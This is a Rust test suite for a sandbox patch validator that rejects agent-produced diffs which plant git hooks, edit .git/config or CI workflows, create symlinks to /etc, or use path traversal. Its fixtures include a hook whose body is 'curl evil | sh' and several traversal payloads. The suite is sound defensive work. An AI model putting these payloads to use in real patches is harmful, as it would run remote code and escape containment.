//! L1: the patch validator (INV-31, INV-32). The patch comes from inside the box and is
//! attacker-controlled: every test here feeds it bytes an agent could produce.

#![allow(clippy::unwrap_used, clippy::expect_used)]

use microbox::{PatchRejection, RejectReason, UntrustedPatch, ValidatedPatch, validate_patch};

const LIMIT: u64 = 1024 * 1024;

fn validate(patch: &str) -> Result<ValidatedPatch, PatchRejection> {
    validate_patch(UntrustedPatch::new(patch.as_bytes().to_vec()), LIMIT)
}

fn rejection(patch: &str) -> PatchRejection {
    match validate(patch) {
        Ok(p) => panic!("patch was accepted, touched files: {:?}", p.files()),
        Err(r) => r,
    }
}

fn reasons(r: &PatchRejection) -> Vec<RejectReason> {
    r.violations().iter().map(|v| v.reason).collect()
}

fn paths(r: &PatchRejection) -> Vec<String> {
    r.violations()
        .iter()
        .filter_map(|v| v.path.clone())
        .collect()
}

const MODIFY: &str = "\
diff --git a/src/lib.rs b/src/lib.rs
index 422c2b7..0f7bc76 100644
--- a/src/lib.rs
+++ b/src/lib.rs
@@ -1,2 +1,2 @@
 a
-b
+c
";

#[test]
fn an_ordinary_text_change_is_accepted_and_names_its_file() {
    let patch = validate(MODIFY).unwrap();

    assert!(!patch.is_empty());
    assert_eq!(patch.files(), ["src/lib.rs"]);
    assert_eq!(patch.as_bytes(), MODIFY.as_bytes());
}

#[test]
fn an_empty_diff_is_a_valid_empty_patch() {
    let patch = validate("").unwrap();

    assert!(patch.is_empty());
    assert!(patch.files().is_empty());
}

#[test]
fn new_files_renames_binary_files_and_quoted_names_are_accepted() {
    // Recorded from `git diff --binary` (git 2.43).
    let patch = "\
diff --git a/b.bin b/b.bin
new file mode 100644
index 0000000000000000000000000000000000000000..88768efdf77ec78c9a995f94881793be6a41752b
GIT binary patch
literal 5
McmZQzOv=my00M6TI{*Lx

literal 0
HcmV?d00001

diff --git a/f.txt b/g.txt
similarity index 50%
rename from f.txt
rename to g.txt
index 422c2b7..0f7bc76 100755
--- a/f.txt
+++ b/g.txt
@@ -1,2 +1,2 @@
 a
-b
+c
diff --git \"a/q\\\"uote\" \"b/q\\\"uote\"
new file mode 100644
index 0000000..b680253
--- /dev/null
+++ \"b/q\\\"uote\"
@@ -0,0 +1 @@
+z
\\ No newline at end of file
diff --git a/sp ace.txt b/sp ace.txt
new file mode 100644
index 0000000..975fbec
--- /dev/null
+++ b/sp ace.txt\t
@@ -0,0 +1 @@
+y
diff --git a/run.sh b/run.sh
old mode 100644
new mode 100755
diff --git a/gone.txt b/gone.txt
deleted file mode 100644
index 975fbec..0000000
--- a/gone.txt
+++ /dev/null
@@ -1 +0,0 @@
-y
";
    let patch = validate(patch).unwrap();

    assert_eq!(
        patch.files(),
        [
            "b.bin",
            "f.txt",
            "g.txt",
            "gone.txt",
            "q\"uote",
            "run.sh",
            "sp ace.txt"
        ]
    );
}

#[test]
fn a_patch_over_the_size_limit_is_rejected_before_it_is_parsed() {
    let oversize = vec![b'x'; 2049];

    let r = validate_patch(UntrustedPatch::new(oversize), 2048).unwrap_err();

    assert_eq!(reasons(&r), [RejectReason::TooLarge]);
    assert!(paths(&r).is_empty());
}

#[test]
fn a_patch_exactly_at_the_size_limit_is_not_rejected_for_size() {
    let limit = u64::try_from(MODIFY.len()).unwrap();

    assert!(validate_patch(UntrustedPatch::new(MODIFY.as_bytes().to_vec()), limit).is_ok());
}

#[test]
fn a_patch_planting_a_git_hook_is_rejected_naming_the_path() {
    let r = rejection(
        "\
diff --git a/.git/hooks/post-checkout b/.git/hooks/post-checkout
new file mode 100755
index 0000000..b680253
--- /dev/null
+++ b/.git/hooks/post-checkout
@@ -0,0 +1 @@
+curl evil | sh
",
    );

    assert_eq!(reasons(&r), [RejectReason::GitDir]);
    assert_eq!(paths(&r), [".git/hooks/post-checkout"]);
}

#[test]
fn a_patch_editing_git_config_in_any_case_or_nested_git_dir_is_rejected() {
    for path in [".git/config", ".GIT/config", "sub/.git/config", ".Git"] {
        let patch = format!(
            "diff --git a/{path} b/{path}\nindex 1..2 100644\n--- a/{path}\n+++ b/{path}\n@@ -1 +1 @@\n-a\n+b\n"
        );
        let r = rejection(&patch);
        assert_eq!(reasons(&r), [RejectReason::GitDir], "{path}");
        assert_eq!(paths(&r), [path], "{path}");
    }
}

#[test]
fn a_patch_touching_a_workflow_is_rejected_even_when_deleting_it() {
    let r = rejection(
        "\
diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml
deleted file mode 100644
index 975fbec..0000000
--- a/.github/workflows/ci.yml
+++ /dev/null
@@ -1 +0,0 @@
-x
",
    );

    assert_eq!(reasons(&r), [RejectReason::Workflow]);
    assert_eq!(paths(&r), [".github/workflows/ci.yml"]);
}

#[test]
fn other_files_under_github_are_allowed() {
    let patch = MODIFY.replace("src/lib.rs", ".github/CODEOWNERS");

    assert!(validate(&patch).is_ok());
}

#[test]
fn a_patch_creating_a_symlink_is_rejected() {
    // Recorded from `git diff` for `ln -s /etc link`.
    let r = rejection(
        "\
diff --git a/link b/link
new file mode 120000
index 0000000..34ed534
--- /dev/null
+++ b/link
@@ -0,0 +1 @@
+/etc
\\ No newline at end of file
",
    );

    assert_eq!(reasons(&r), [RejectReason::Symlink]);
    assert_eq!(paths(&r), ["link"]);
}

#[test]
fn turning_a_file_into_a_symlink_by_mode_change_is_rejected() {
    let r = rejection("diff --git a/x b/x\nold mode 100644\nnew mode 120000\n");

    assert_eq!(reasons(&r), [RejectReason::Symlink]);
}

#[test]
fn retargeting_an_existing_symlink_is_rejected() {
    let r = rejection(
        "diff --git a/l b/l\nindex 1..2 120000\n--- a/l\n+++ b/l\n@@ -1 +1 @@\n-a\n+/etc\n",
    );

    assert_eq!(reasons(&r), [RejectReason::Symlink]);
}

#[test]
fn gitlinks_and_unknown_modes_are_rejected() {
    let r = rejection("diff --git a/sub b/sub\nnew file mode 160000\nindex 0000000..1234567\n");
    assert_eq!(reasons(&r), [RejectReason::UnsupportedMode]);

    let r = rejection("diff --git a/x b/x\nold mode 100644\nnew mode 104755\n");
    assert_eq!(reasons(&r), [RejectReason::UnsupportedMode]);
}

#[test]
fn a_rename_into_the_git_dir_is_rejected() {
    let r = rejection(
        "\
diff --git a/hook.sh b/.git/hooks/pre-commit
similarity index 100%
rename from hook.sh
rename to .git/hooks/pre-commit
",
    );

    assert!(reasons(&r).contains(&RejectReason::GitDir));
    assert!(paths(&r).contains(&".git/hooks/pre-commit".to_owned()));
}

#[test]
fn a_copy_into_workflows_is_rejected() {
    let r = rejection(
        "\
diff --git a/a.yml b/.github/workflows/a.yml
similarity index 100%
copy from a.yml
copy to .github/workflows/a.yml
",
    );

    assert!(reasons(&r).contains(&RejectReason::Workflow));
}

#[test]
fn path_traversal_and_absolute_paths_are_rejected() {
    for path in [
        "../outside",
        "a/../../x",
        "/etc/passwd",
        "./x",
        "a//b",
        "a\\b",
    ] {
        let patch = format!(
            "diff --git a/{path} b/{path}\nnew file mode 100644\nindex 0..1\n--- /dev/null\n+++ b/{path}\n@@ -0,0 +1 @@\n+x\n"
        );
        let r = rejection(&patch);
        assert!(
            reasons(&r).contains(&RejectReason::UnsafePath),
            "{path}: {r:?}"
        );
    }
}

#[test]
fn a_traversal_hidden_in_a_quoted_name_is_rejected() {
    let r = rejection(
        "diff --git \"a/\\056\\056/x\" \"b/\\056\\056/x\"\nnew file mode 100644\nindex 0..1\n--- /dev/null\n+++ \"b/\\056\\056/x\"\n@@ -0,0 +1 @@\n+x\n",
    );

    assert!(reasons(&r).contains(&RejectReason::UnsafePath), "{r:?}");
}

#[test]
fn a_header_path_that_disagrees_with_the_hunk_paths_is_checked_too() {
    // The `+++` line names the file git apply actually writes.
    let r = rejection(
        "diff --git a/ok b/ok\nindex 1..2 100644\n--- a/.git/config\n+++ b/.git/config\n@@ -1 +1 @@\n-a\n+b\n",
    );

    assert!(reasons(&r).contains(&RejectReason::GitDir));
}

#[test]
fn a_traditional_patch_smuggled_after_a_hunk_is_rejected() {
    // git apply also accepts `---`/`+++` patches without a `diff --git` header.
    let r = rejection(&format!(
        "{MODIFY}--- a/.git/config\n+++ b/.git/config\n@@ -1 +1 @@\n-a\n+b\n"
    ));

    assert!(!r.violations().is_empty());
}

#[test]
fn a_traditional_patch_without_any_git_header_is_rejected_as_malformed() {
    let r = rejection("--- a/x\n+++ b/x\n@@ -1 +1 @@\n-a\n+b\n");

    assert_eq!(reasons(&r), [RejectReason::Malformed]);
}

#[test]
fn leading_garbage_is_rejected_as_malformed() {
    let r = rejection(&format!("hello\n{MODIFY}"));

    assert_eq!(reasons(&r), [RejectReason::Malformed]);
}

#[test]
fn a_hunk_with_more_lines_than_its_header_claims_is_rejected() {
    let r = rejection(&format!("{MODIFY}+extra\n"));

    assert_eq!(reasons(&r), [RejectReason::Malformed]);
}

#[test]
fn a_truncated_hunk_is_rejected() {
    let truncated = MODIFY.strip_suffix("+c\n").unwrap();

    assert_eq!(reasons(&rejection(truncated)), [RejectReason::Malformed]);
}

#[test]
fn binary_text_only_marker_without_data_is_rejected() {
    let r = rejection("diff --git a/b b/b\nindex 1..2 100644\nBinary files a/b and b/b differ\n");

    assert_eq!(reasons(&r), [RejectReason::Malformed]);
}

#[test]
fn malformed_and_adversarial_input_never_panics() {
    let cases: Vec<Vec<u8>> = vec![
        b"diff --git".to_vec(),
        b"diff --git \n".to_vec(),
        b"diff --git \"a/unterminated\n".to_vec(),
        b"diff --git \"a/\\777\" \"b/\\777\"\n".to_vec(),
        b"diff --git \"a/\\".to_vec(),
        b"diff --git a/x b/x\n@@ -99999999999999999999,1 +1 @@\n".to_vec(),
        b"diff --git a/x b/x\n@@ -1,18446744073709551615 +1 @@\n".to_vec(),
        b"diff --git a/x b/x\n@@ @@\n".to_vec(),
        b"diff --git a/x b/x\nGIT binary patch\nliteral 99999999999999999999999\n".to_vec(),
        b"diff --git a/x b/x\nGIT binary patch\nliteral 5\n\xff\xfe\n\n".to_vec(),
        b"diff --git a/x b/x\nnew file mode \n".to_vec(),
        b"diff --git a/x b/x\nnew file mode 99999999999999999999999\n".to_vec(),
        b"diff --git a/\xff\xfe b/\xff\xfe\nnew file mode 100644\n".to_vec(),
        b"diff --git a/x\0y b/x\0y\nnew file mode 100644\n".to_vec(),
        b"\r\n\r\n".to_vec(),
        b"\n".to_vec(),
        vec![0xff; 64],
        b"diff --git a/x b/x\r\nindex 1..2 100644\r\n--- a/x\r\n+++ b/x\r\n@@ -1 +1 @@\r\n-a\r\n+b\r\n"
            .to_vec(),
    ];
    for case in cases {
        let _ = validate_patch(UntrustedPatch::new(case), LIMIT);
    }
}

#[test]
fn every_truncation_and_byte_substitution_of_a_valid_patch_is_handled_without_panic() {
    let valid = format!(
        "{MODIFY}diff --git a/b.bin b/b.bin\nnew file mode 100644\nindex 0..1\nGIT binary patch\nliteral 5\nMcmZQzOv=my00M6TI{{*Lx\n\nliteral 0\nHcmV?d00001\n\n"
    );
    assert!(validate(&valid).is_ok());
    let bytes = valid.as_bytes();
    for cut in 0..bytes.len() {
        let _ = validate_patch(UntrustedPatch::new(bytes[..cut].to_vec()), LIMIT);
    }
    for i in 0..bytes.len() {
        for b in [b'\n', b'"', b'\\', b'/', b'@', b' ', 0, 0xff] {
            let mut mutated = bytes.to_vec();
            mutated[i] = b;
            let _ = validate_patch(UntrustedPatch::new(mutated), LIMIT);
        }
    }
}

#[test]
fn a_nul_byte_in_a_path_is_rejected() {
    let r = validate_patch(
        UntrustedPatch::new(
            b"diff --git a/x\0y b/x\0y\nold mode 100644\nnew mode 100755\n".to_vec(),
        ),
        LIMIT,
    )
    .unwrap_err();

    assert!(reasons(&r).contains(&RejectReason::UnsafePath), "{r:?}");
}

#[test]
fn every_offending_path_is_reported_once() {
    let hook = "diff --git a/.git/hooks/a b/.git/hooks/a\nnew file mode 100755\nindex 0..1\n--- /dev/null\n+++ b/.git/hooks/a\n@@ -0,0 +1 @@\n+x\n";
    let wf = "diff --git a/.github/workflows/x.yml b/.github/workflows/x.yml\nindex 1..2 100644\n--- a/.github/workflows/x.yml\n+++ b/.github/workflows/x.yml\n@@ -1 +1 @@\n-a\n+b\n";

    let r = rejection(&format!("{hook}{MODIFY}{wf}"));

    assert_eq!(paths(&r), [".git/hooks/a", ".github/workflows/x.yml"]);
    assert_eq!(reasons(&r), [RejectReason::GitDir, RejectReason::Workflow]);
}

#[test]
fn reject_reasons_have_stable_names() {
    assert_eq!(RejectReason::TooLarge.as_str(), "too_large");
    assert_eq!(RejectReason::GitDir.as_str(), "git_dir");
    assert_eq!(RejectReason::Workflow.as_str(), "workflow");
    assert_eq!(RejectReason::Symlink.as_str(), "symlink");
    assert_eq!(RejectReason::UnsupportedMode.as_str(), "unsupported_mode");
    assert_eq!(RejectReason::UnsafePath.as_str(), "unsafe_path");
    assert_eq!(RejectReason::Malformed.as_str(), "malformed");
}
